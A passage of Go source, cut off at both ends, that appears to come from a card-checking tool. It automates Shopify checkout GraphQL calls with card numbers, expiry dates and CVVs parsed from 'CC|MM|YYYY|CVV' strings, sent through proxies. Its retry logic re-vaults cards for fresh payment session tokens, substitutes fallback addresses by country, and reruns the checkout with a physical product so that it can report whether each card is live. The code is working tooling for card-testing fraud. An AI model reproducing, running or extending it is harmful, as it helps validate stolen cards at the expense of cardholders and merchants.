						"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
						"taxes":                 proposalVars["taxes"],
						"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
						"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
						"nonNegotiableTerms":    nil,
						"scriptFingerprint":     proposalVars["scriptFingerprint"],
						"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
					},
					"operationName": "Proposal",
				}
				_, fp1Txt, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fp1Body)
				if ctx.Err() != nil {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				newStrat := deliveryStrategy
				newShip := shippingAmount
				newTax := taxAmount
				if fp1j := func() map[string]interface{} {
					var m map[string]interface{}
					json.Unmarshal([]byte(fp1Txt), &m)
					return m
				}(); fp1j != nil {
					sp1 := navMap(fp1j, "data", "session", "negotiate", "result", "sellerProposal")
					if sp1 != nil {
						if dlLines := navSlice(sp1, "delivery", "deliveryLines"); len(dlLines) > 0 {
							if dlm := navMap(dlLines[0]); dlm != nil {
								if avail := navSlice(dlm, "availableDeliveryStrategies"); len(avail) > 0 {
									if stm := navMap(avail[0]); stm != nil {
										if h := fmt.Sprintf("%v", stm["handle"]); h != "" && h != "<nil>" {
											newStrat = h
										}
										if amt := navMap(stm, "amount", "value"); amt != nil {
											newShip = fmt.Sprintf("%v", amt["amount"])
										}
									}
								}
							}
						}
						if taxM := navMap(sp1, "tax", "totalTaxAmount", "value"); taxM != nil {
							newTax = fmt.Sprintf("%v", taxM["amount"])
						}
					}
				}

				// Re-propose delivery with fresh strategy
				fp1Body["query"] = queryProposalDelivery
				vars1 := fp1Body["variables"].(map[string]interface{})
				dl1 := vars1["delivery"].(map[string]interface{})
				dlLines1 := dl1["deliveryLines"].([]interface{})
				dlLine1 := dlLines1[0].(map[string]interface{})
				dlLine1["selectedDeliveryStrategy"] = map[string]interface{}{
					"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
					"options":                  map[string]interface{}{},
				}
				dlLine1["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
				dlLine1["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": newShip, "currencyCode": currency}}
				dlLine1["destinationChanged"] = false
				vars1["payment"].(map[string]interface{})["billingAddress"] = map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1": addr.Address1, "address2": "", "city": addr.City,
						"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
						"firstName": firstName, "lastName": lastName,
						"zoneCode": addr.ZoneCode, "phone": addr.Phone,
					},
				}
				doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fp1Body) //nolint
				if ctx.Err() != nil {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}

				// Re-submit with fresh delivery strategy
				fsv := freshSubmitVars()
				if inp := fsv["input"].(map[string]interface{}); inp != nil {
					if fDel, ok := inp["delivery"].(map[string]interface{}); ok {
						if fdLines, ok := fDel["deliveryLines"].([]interface{}); ok && len(fdLines) > 0 {
							if fdl, ok := fdLines[0].(map[string]interface{}); ok {
								fdl["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{"phone": addr.Phone},
								}
								fdl["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": newShip, "currencyCode": currency}}
							}
						}
					}
					if fTax, ok := inp["taxes"].(map[string]interface{}); ok {
						if pt, ok := fTax["proposedTotalAmount"].(map[string]interface{}); ok {
							if v, ok := pt["value"].(map[string]interface{}); ok {
								v["amount"] = newTax
							}
						}
					}
				}
				fsd := map[string]interface{}{"query": mutationSubmit, "variables": fsv, "operationName": "SubmitForCompletion"}
				_, fst, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, fsd)
				if fst != "" {
					var fsj map[string]interface{}
					if json.Unmarshal([]byte(fst), &fsj) == nil {
						if fsr := navMap(fsj, "data", "submitForCompletion"); fsr != nil {
							ft := fmt.Sprintf("%v", fsr["__typename"])
							if ft == "SubmitSuccess" || ft == "SubmitAlreadyAccepted" || ft == "SubmittedForCompletion" || ft == "SubmitSuccessWithReceipt" {
								return evalRetrySubmit(ctx, fsr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
							} else if ft == "SubmitFailed" {
								return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", fsr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", fsr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
							} else if ft == "SubmitRejected" {
								ferrs := navSlice(fsr, "errors")
								if len(ferrs) > 0 {
									if fem, ok := ferrs[0].(map[string]interface{}); ok {
										fc := fmt.Sprintf("%v", fem["code"])
										flm := fmt.Sprintf("%v", fem["localizedMessage"])
										if fc != "" && fc != "<nil>" {
											return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(fc)), Code: rawCodeValue(fc), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
										return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(flm)), Gateway: gateway, Price: totalPrice, Currency: currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{Success: false, Response: "DELIVERY_OPTIONS_CHANGED", Gateway: gateway, Price: totalPrice, Currency: currency}
			}

			// - Retry 2: price mismatch / order total changed -
			isPriceMismatch := code == "MERCHANDISE_EXPECTED_PRICE_MISMATCH" ||
				code == "ORDER_TOTAL_CHANGED" ||
				strings.Contains(combinedLower, "order total has changed")

			if isPriceMismatch {
				// Extract new running total from sellerProposal in submit response
				newTotal := ""
				if sp := navMap(submitResult, "sellerProposal"); sp != nil {
					for _, k := range []string{"runningTotal", "totalAmount", "total"} {
						if v := navMap(sp, k, "value"); v != nil {
							if a := fmt.Sprintf("%v", v["amount"]); a != "" && a != "<nil>" {
								newTotal = a
								break
							}
						}
					}
				}
				if newTotal == "" {
					// regex fallback on raw text
					if m := regexp.MustCompile(`"(?:runningTotal|totalAmount)"[^}]{0,200}?"amount"\s*:\s*"([0-9]+\.[0-9]+)"`).FindStringSubmatch(submitText); len(m) > 1 {
						newTotal = m[1]
					}
				}
				// Re-submit with same body (merchandise already uses {"any":true})
				psvCopy := freshSubmitVars()
				psd := map[string]interface{}{"query": mutationSubmit, "variables": psvCopy, "operationName": "SubmitForCompletion"}
				_, pst, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, psd)
				if pst != "" {
					var psj map[string]interface{}
					if json.Unmarshal([]byte(pst), &psj) == nil {
						if psr := navMap(psj, "data", "submitForCompletion"); psr != nil {
							pt2 := fmt.Sprintf("%v", psr["__typename"])
							if pt2 == "SubmitSuccess" || pt2 == "SubmitAlreadyAccepted" || pt2 == "SubmittedForCompletion" || pt2 == "SubmitSuccessWithReceipt" {
								if newTotal != "" {
									totalPrice = newTotal
								}
								return evalRetrySubmit(ctx, psr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
							} else if pt2 == "SubmitFailed" {
								return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", psr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", psr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
							} else if pt2 == "SubmitRejected" {
								perrs := navSlice(psr, "errors")
								if len(perrs) > 0 {
									if pem, ok := perrs[0].(map[string]interface{}); ok {
										pc := fmt.Sprintf("%v", pem["code"])
										plm := fmt.Sprintf("%v", pem["localizedMessage"])
										if pc != "" && pc != "<nil>" {
											return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(pc)), Code: rawCodeValue(pc), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
										return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(plm)), Gateway: gateway, Price: totalPrice, Currency: currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{Success: false, Response: "ORDER_TOTAL_CHANGED", Gateway: gateway, Price: totalPrice, Currency: currency}
			}

			isDeliveryAddr := code == "DELIVERY_ADDRESS" ||
				code == "DELIVERY_ADDRESS_INVALID" ||
				code == "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE" ||
				code == "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE" ||
				strings.Contains(combinedLower, "delivery address") ||
				strings.Contains(combinedLower, "address is invalid") ||
				strings.Contains(combinedLower, "not deliver to this address") ||
				strings.Contains(combinedLower, "ship to this address") ||
				strings.Contains(combinedLower, "no delivery strategy") ||
				strings.Contains(combinedLower, "no delivery available")

			if isDeliveryAddr {
				// Use the api.py deliveryFallbackCC map: NZ-AU, AU-US, etc.
				fbCC := "US"
				if mapped, ok := deliveryFallbackCC[addr.CountryCode]; ok {
					fbCC = mapped
				}
				fbAddr := pickAddrByCountry(fbCC)
				fbShipBody := map[string]interface{}{
					"query": queryProposalShipping,
					"variables": map[string]interface{}{
						"sessionInput": map[string]interface{}{"sessionToken": sst},
						"queueToken":   queueToken,
						"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
						"delivery": map[string]interface{}{
							"deliveryLines": []interface{}{map[string]interface{}{
								"destination": map[string]interface{}{
									"partialStreetAddress": map[string]interface{}{
										"address1": fbAddr.Address1, "address2": "", "city": fbAddr.City,
										"countryCode": fbAddr.CountryCode, "postalCode": fbAddr.PostalCode,
										"firstName": firstName, "lastName": lastName,
										"zoneCode": fbAddr.ZoneCode, "phone": fbAddr.Phone,
									},
								},
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"any": true},
								"deliveryMethodTypes":    []string{"SHIPPING"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     true,
							}},
							"noDeliveryRequired":            []interface{}{},
							"useProgressiveRates":           false,
							"prefetchShippingRatesStrategy": nil,
							"supportsSplitShipping":         true,
						},
						"deliveryExpectations":  map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
						"merchandise":           map[string]interface{}{"merchandiseLines": merchandiseLines},
						"payment":               map[string]interface{}{"totalAmount": map[string]interface{}{"any": true}, "paymentLines": []interface{}{}, "billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": fbAddr.CountryCode, "lastName": "", "zoneCode": fbAddr.ZoneCode, "phone": ""}}},
						"buyerIdentity":         proposalVars["buyerIdentity"],
						"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
						"taxes":                 proposalVars["taxes"],
						"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
						"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
						"nonNegotiableTerms":    nil,
						"scriptFingerprint":     proposalVars["scriptFingerprint"],
						"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
					},
					"operationName": "Proposal",
				}
				_, fbShipTxt, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fbShipBody)
				if ctx.Err() != nil {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				fbStrat := deliveryStrategy
				fbShip := shippingAmount
				fbTax := taxAmount
				if fbj := func() map[string]interface{} {
					var m map[string]interface{}
					json.Unmarshal([]byte(fbShipTxt), &m)
					return m
				}(); fbj != nil {
					if sp := navMap(fbj, "data", "session", "negotiate", "result", "sellerProposal"); sp != nil {
						if dlLines := navSlice(sp, "delivery", "deliveryLines"); len(dlLines) > 0 {
							if dlm := navMap(dlLines[0]); dlm != nil {
								if avail := navSlice(dlm, "availableDeliveryStrategies"); len(avail) > 0 {
									if stm := navMap(avail[0]); stm != nil {
										if h := fmt.Sprintf("%v", stm["handle"]); h != "" && h != "<nil>" {
											fbStrat = h
										}
										if amt := navMap(stm, "amount", "value"); amt != nil {
											fbShip = fmt.Sprintf("%v", amt["amount"])
										}
									}
								}
							}
						}
						if taxM := navMap(sp, "tax", "totalTaxAmount", "value"); taxM != nil {
							fbTax = fmt.Sprintf("%v", taxM["amount"])
						}
					}
				}
				// Re-propose delivery with fallback address + fresh strategy
				fbDelBody := deepCopyMap(fbShipBody)
				fbDelBody["query"] = queryProposalDelivery
				if fv, ok := fbDelBody["variables"].(map[string]interface{}); ok {
					if fdel, ok := fv["delivery"].(map[string]interface{}); ok {
						if fdll, ok := fdel["deliveryLines"].([]interface{}); ok && len(fdll) > 0 {
							if fdl, ok := fdll[0].(map[string]interface{}); ok {
								fdl["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": fbStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{},
								}
								fdl["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
								fdl["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": fbShip, "currencyCode": currency}}
								fdl["destinationChanged"] = false
							}
						}
					}
					if fp, ok := fv["payment"].(map[string]interface{}); ok {
						fp["billingAddress"] = map[string]interface{}{
							"streetAddress": map[string]interface{}{
								"address1": fbAddr.Address1, "address2": "", "city": fbAddr.City,
								"countryCode": fbAddr.CountryCode, "postalCode": fbAddr.PostalCode,
								"firstName": firstName, "lastName": lastName,
								"zoneCode": fbAddr.ZoneCode, "phone": fbAddr.Phone,
							},
						}
					}
					if bi, ok := fv["buyerIdentity"].(map[string]interface{}); ok {
						if cust, ok := bi["customer"].(map[string]interface{}); ok {
							cust["countryCode"] = fbAddr.CountryCode
						}
						bi["phoneCountryCode"] = fbAddr.CountryCode
					}
				}
				doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, fbDelBody) //nolint
				if ctx.Err() != nil {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				// Re-submit with fallback address
				fbsv := freshSubmitVars()
				if inp, ok := fbsv["input"].(map[string]interface{}); ok {
					if fDel, ok := inp["delivery"].(map[string]interface{}); ok {
						if fdLines, ok := fDel["deliveryLines"].([]interface{}); ok && len(fdLines) > 0 {
							if fdl, ok := fdLines[0].(map[string]interface{}); ok {
								fdl["selectedDeliveryStrategy"] = map[string]interface{}{
									"deliveryStrategyByHandle": map[string]interface{}{"handle": fbStrat, "customDeliveryRate": false},
									"options":                  map[string]interface{}{"phone": fbAddr.Phone},
								}
								fdl["expectedTotalPrice"] = map[string]interface{}{"any": true}
								if dest, ok := fdl["destination"].(map[string]interface{}); ok {
									if sa, ok := dest["streetAddress"].(map[string]interface{}); ok {
										sa["address1"] = fbAddr.Address1
										sa["city"] = fbAddr.City
										sa["countryCode"] = fbAddr.CountryCode
										sa["postalCode"] = fbAddr.PostalCode
										sa["zoneCode"] = fbAddr.ZoneCode
										sa["phone"] = fbAddr.Phone
									}
								}
							}
						}
					}
					if fPay, ok := inp["payment"].(map[string]interface{}); ok {
						if fPl, ok := fPay["paymentLines"].([]interface{}); ok && len(fPl) > 0 {
							if fPlm, ok := fPl[0].(map[string]interface{}); ok {
								if dpm, ok := fPlm["paymentMethod"].(map[string]interface{}); ok {
									if dcard, ok := dpm["directPaymentMethod"].(map[string]interface{}); ok {
										dcard["billingAddress"] = map[string]interface{}{
											"streetAddress": map[string]interface{}{
												"address1": fbAddr.Address1, "address2": "",
												"city": fbAddr.City, "countryCode": fbAddr.CountryCode,
												"postalCode": fbAddr.PostalCode, "firstName": firstName,
												"lastName": lastName, "zoneCode": fbAddr.ZoneCode, "phone": fbAddr.Phone,
											},
										}
									}
								}
							}
						}
					}
					if fTax, ok := inp["taxes"].(map[string]interface{}); ok {
						if pt, ok := fTax["proposedTotalAmount"].(map[string]interface{}); ok {
							if v, ok := pt["value"].(map[string]interface{}); ok {
								v["amount"] = fbTax
							}
						}
					}
				}
				fbsd := map[string]interface{}{"query": mutationSubmit, "variables": fbsv, "operationName": "SubmitForCompletion"}
				_, fbst, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, fbsd)
				if fbst != "" {
					var fbj2 map[string]interface{}
					if json.Unmarshal([]byte(fbst), &fbj2) == nil {
						if fbr := navMap(fbj2, "data", "submitForCompletion"); fbr != nil {
							fbt := fmt.Sprintf("%v", fbr["__typename"])
							if fbt == "SubmitSuccess" || fbt == "SubmitAlreadyAccepted" || fbt == "SubmittedForCompletion" || fbt == "SubmitSuccessWithReceipt" {
								return evalRetrySubmit(ctx, fbr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
							} else if fbt == "SubmitFailed" {
								return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", fbr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", fbr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
							} else if fbt == "SubmitRejected" {
								fberrs := navSlice(fbr, "errors")
								if len(fberrs) > 0 {
									if fbem, ok := fberrs[0].(map[string]interface{}); ok {
										fbc := fmt.Sprintf("%v", fbem["code"])
										fblm := fmt.Sprintf("%v", fbem["localizedMessage"])
										if fbc != "" && fbc != "<nil>" {
											return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(fbc)), Code: rawCodeValue(fbc), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
										return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(fblm)), Gateway: gateway, Price: totalPrice, Currency: currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{Success: false, Response: "DELIVERY_ADDRESS", Gateway: gateway, Price: totalPrice, Currency: currency}
			}

			// A simple re-submit won't help; vault session may have expired or
			// Shopify flagged this billing address. Re-vault - fresh token - retry.
			// -- MISSING_CREDIT_CARD_SESSION_INFORMATION: re-vault and retry ---
			isMissingSession := strings.Contains(combinedLower, "missing credit card session") ||
				strings.Contains(combinedLower, "credit card session information")
			if isMissingSession {
				freshTok, freshErr := doVault()
				if freshErr == nil && freshTok != "" {
					rvCopy2 := freshSubmitVars()
					if inp, ok := rvCopy2["input"].(map[string]interface{}); ok {
						if pay, ok := inp["payment"].(map[string]interface{}); ok {
							if pls, ok := pay["paymentLines"].([]interface{}); ok && len(pls) > 0 {
								if pl, ok := pls[0].(map[string]interface{}); ok {
									if pm, ok := pl["paymentMethod"].(map[string]interface{}); ok {
										if dpm, ok := pm["directPaymentMethod"].(map[string]interface{}); ok {
											dpm["sessionId"] = freshTok
										}
									}
								}
							}
						}
					}
					rv2d := map[string]interface{}{"query": mutationSubmit, "variables": rvCopy2, "operationName": "SubmitForCompletion"}
					_, rv2t, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, rv2d)
					if rv2t != "" {
						var rv2j map[string]interface{}
						if json.Unmarshal([]byte(rv2t), &rv2j) == nil {
							rv2sd := navMap(rv2j, "data", "submitForCompletion")
							return evalRetrySubmit(ctx, rv2sd, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
						}
					}
				}
			}

			isCustomValidation := code == "VALIDATION_CUSTOM" ||
				code == "PAYMENT_GATEWAY_VALIDATION_ERROR"

			if isCustomValidation {
				// Step A: re-vault the card to get a fresh PCI session token
				freshToken, _ := doVault()

				// Step B: build submit copy, patch fresh token if we got one
				rvCopy := freshSubmitVars()
				if freshToken != "" {
					if inp, ok := rvCopy["input"].(map[string]interface{}); ok {
						if pay, ok := inp["payment"].(map[string]interface{}); ok {
							if pls, ok := pay["paymentLines"].([]interface{}); ok && len(pls) > 0 {
								if pl, ok := pls[0].(map[string]interface{}); ok {
									if pm, ok := pl["paymentMethod"].(map[string]interface{}); ok {
										if dpm, ok := pm["directPaymentMethod"].(map[string]interface{}); ok {
											dpm["sessionId"] = freshToken
										}
									}
								}
							}
						}
					}
				}

				rvd := map[string]interface{}{"query": mutationSubmit, "variables": rvCopy, "operationName": "SubmitForCompletion"}
				_, rvt, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, rvd)
				if rvt != "" {
					var rvj map[string]interface{}
					if json.Unmarshal([]byte(rvt), &rvj) == nil {
						if rvr := navMap(rvj, "data", "submitForCompletion"); rvr != nil {
							rvt2 := fmt.Sprintf("%v", rvr["__typename"])
							if rvt2 == "SubmitSuccess" || rvt2 == "SubmitAlreadyAccepted" || rvt2 == "SubmittedForCompletion" || rvt2 == "SubmitSuccessWithReceipt" {
								return evalRetrySubmit(ctx, rvr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
							} else if rvt2 == "SubmitFailed" {
								return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", rvr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", rvr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
							} else if rvt2 == "SubmitRejected" {
								rverrs := navSlice(rvr, "errors")
								if len(rverrs) > 0 {
									if rvem, ok := rverrs[0].(map[string]interface{}); ok {
										rvc := fmt.Sprintf("%v", rvem["code"])
										rvlm := fmt.Sprintf("%v", rvem["localizedMessage"])
										rvnlm := fmt.Sprintf("%v", rvem["nonLocalizedMessage"])
										if rvc != "" && rvc != "<nil>" && rvc != "VALIDATION_CUSTOM" {
											return CheckResult{Success: false, Response: extractCleanResponse(rvc), Code: rawCodeValue(rvc), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
										if rvlm != "" && rvlm != "<nil>" {
											return CheckResult{Success: false, Response: extractCleanResponse(rvlm), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
										if rvnlm != "" && rvnlm != "<nil>" {
											return CheckResult{Success: false, Response: extractCleanResponse(rvnlm), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
									}
								}
							}
						}
					}
				}
				return CheckResult{Success: false, Response: "VALIDATION_CUSTOM", Gateway: gateway, Price: totalPrice, Currency: currency}
			}

			isTaxNew := code == "TAX_NEW_TAX_MUST_BE_ACCEPTED" ||
				strings.Contains(combinedLower, "new tax") ||
				strings.Contains(combinedLower, "tax must be accepted")

			if isTaxNew {
				// extract new tax total from sellerProposal inside the submit response
				newTaxAmt := taxAmount
				if sp := navMap(submitResult, "sellerProposal"); sp != nil {
					for _, k := range []string{"tax", "taxes"} {
						if tv := navMap(sp, k, "totalTaxAmount", "value"); tv != nil {
							if a := fmt.Sprintf("%v", tv["amount"]); a != "" && a != "<nil>" {
								newTaxAmt = a
								break
							}
						}
					}
				}
				// also try regex fallback on raw submit text
				if newTaxAmt == taxAmount {
					if m := regexp.MustCompile(`"totalTaxAmount"[^}]{0,200}?"amount"\s*:\s*"([0-9]+\.[0-9]+)"`).FindStringSubmatch(submitText); len(m) > 1 {
						newTaxAmt = m[1]
					}
				}
				txCopy := freshSubmitVars()
				if inp, ok := txCopy["input"].(map[string]interface{}); ok {
					if taxes, ok := inp["taxes"].(map[string]interface{}); ok {
						if pt, ok := taxes["proposedTotalAmount"].(map[string]interface{}); ok {
							if v, ok := pt["value"].(map[string]interface{}); ok {
								v["amount"] = newTaxAmt
							}
						}
					}
				}
				txd := map[string]interface{}{"query": mutationSubmit, "variables": txCopy, "operationName": "SubmitForCompletion"}
				_, txt2, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, txd)
				if txt2 != "" {
					var txj map[string]interface{}
					if json.Unmarshal([]byte(txt2), &txj) == nil {
						if txr := navMap(txj, "data", "submitForCompletion"); txr != nil {
							txt3 := fmt.Sprintf("%v", txr["__typename"])
							if txt3 == "SubmitSuccess" || txt3 == "SubmitAlreadyAccepted" || txt3 == "SubmittedForCompletion" || txt3 == "SubmitSuccessWithReceipt" {
								return evalRetrySubmit(ctx, txr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
							} else if txt3 == "SubmitFailed" {
								return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", txr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", txr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
							} else if txt3 == "SubmitRejected" {
								txerrs := navSlice(txr, "errors")
								if len(txerrs) > 0 {
									if txem, ok := txerrs[0].(map[string]interface{}); ok {
										txc := fmt.Sprintf("%v", txem["code"])
										txlm := fmt.Sprintf("%v", txem["localizedMessage"])
										if txc != "" && txc != "<nil>" {
											return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(txc)), Code: rawCodeValue(txc), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
										return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(txlm)), Gateway: gateway, Price: totalPrice, Currency: currency}
									}
								}
							}
						}
					}
				}
				return CheckResult{Success: false, Response: "TAX_NEW_TAX_MUST_BE_ACCEPTED", Gateway: gateway, Price: totalPrice, Currency: currency}
			}

			// -- REQUIRED_ARTIFACTS_UNAVAILABLE: retry once, then fallback to physical product
			isRequiredArtifacts := code == "REQUIRED_ARTIFACTS_UNAVAILABLE"
			if isRequiredArtifacts {
				if !requiresShipping && !triedDigital {
					// Retry same submit once after short delay
					if !opsSleepCtx(ctx, 1*time.Second) {
						return opsAbortResult(ctx, gateway, totalPrice, currency)
					}
					raCopy := freshSubmitVars()
					raData := map[string]interface{}{"query": mutationSubmit, "variables": raCopy, "operationName": "SubmitForCompletion"}
					_, raTxt, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, raData)
					if ctx.Err() != nil {
						return opsAbortResult(ctx, gateway, totalPrice, currency)
					}
					if raTxt != "" {
						var raJ map[string]interface{}
						if json.Unmarshal([]byte(raTxt), &raJ) == nil {
							if raR := navMap(raJ, "data", "submitForCompletion"); raR != nil {
								raT := fmt.Sprintf("%v", raR["__typename"])
								if raT == "SubmitSuccess" || raT == "SubmitAlreadyAccepted" || raT == "SubmittedForCompletion" || raT == "SubmitSuccessWithReceipt" {
									return evalRetrySubmit(ctx, raR, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
								}
							}
						}
					}
					// Fallback: fetch a physical product and re-run full checkout
					physProd, physErr := fetchProductsPhysicalWith(ctx, ourl, proxyStr, ua, acceptLang, jar)
					if physErr == nil && physProd != nil && physProd.VariantID != "" {
						return processCardTraced(ctx, cc, mes, ano, cvv, siteURL, physProd, proxyStr, true, trace, &ua)
					}
				}
				return CheckResult{Success: false, Response: "No delivery available (site ships locally only)", Gateway: gateway, Price: totalPrice, Currency: currency}
			}

			// collect first non-delivery, non-price code for final return
			if firstCode == "" {
				if code != "" {
					firstCode = code
				} else if locMsg != "" && locMsg != "<nil>" {
					firstMsg = locMsg
				}
			}
		}
		if firstCode != "" {
			return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(firstCode)), Code: rawCodeValue(firstCode), Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		if firstMsg != "" {
			return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(firstMsg)), Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(submitText)), Gateway: gateway, Price: totalPrice, Currency: currency}

	case "Throttled", "TooManyRequests":
		// A throttle is not a card verdict. When the answer still carries a
		// receipt the payment was accepted before Shopify throttled the
		// call: go through the receipt / poll handling instead of reporting
		// a bare throttle error and abandoning a paid order.
		if res, ok := submitReceiptVerdict(submitResult, submitText); ok {
			return res
		}
		return CheckResult{Success: false, Response: "THROTTLED", Gateway: gateway, Price: totalPrice, Currency: currency}

	default:
		return CheckResult{Success: false, Response: extractCleanResponse(submitText), Gateway: gateway, Price: totalPrice, Currency: currency}
	}
}

// submitBodyHasReceipt reports whether a submit response carries a receipt.
//
// The receipt itself decides, not only the __typename: a Throttled /
// TooManyRequests answer can still carry the receipt Shopify created before it
// throttled the call, and a partial resolver error can sit next to a finished
// receipt. Falling back to the typename alone reported such a paid order as a
// bare error.
func submitBodyHasReceipt(result map[string]interface{}, body string) bool {
	if submitResultHasReceipt(result) {
		return true
	}
	if len(navMap(result, "receipt")) > 0 {
		return true
	}
	return pollReceiptMap(body) != nil
}

func navMap(m interface{}, keys ...string) map[string]interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	for _, k := range keys {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	return cur
}

func navSlice(m interface{}, keys ...string) []interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	last := keys[len(keys)-1]
	for _, k := range keys[:len(keys)-1] {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	sl, _ := cur[last].([]interface{})
	return sl
}

func deepCopyMap(m map[string]interface{}) map[string]interface{} {
	b, _ := json.Marshal(m)
	var out map[string]interface{}
	json.Unmarshal(b, &out)
	return out
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

type CCData struct {
	CC, Mes, Ano, CVV string
}

func parseCCString(s string) (CCData, error) {
	parts := strings.Split(strings.TrimSpace(s), "|")
	if len(parts) != 4 {
		return CCData{}, fmt.Errorf("invalid CC format - use: CC|MM|YYYY|CVV")
	}
	return CCData{
		CC:  strings.TrimSpace(parts[0]),
		Mes: strings.TrimSpace(parts[1]),
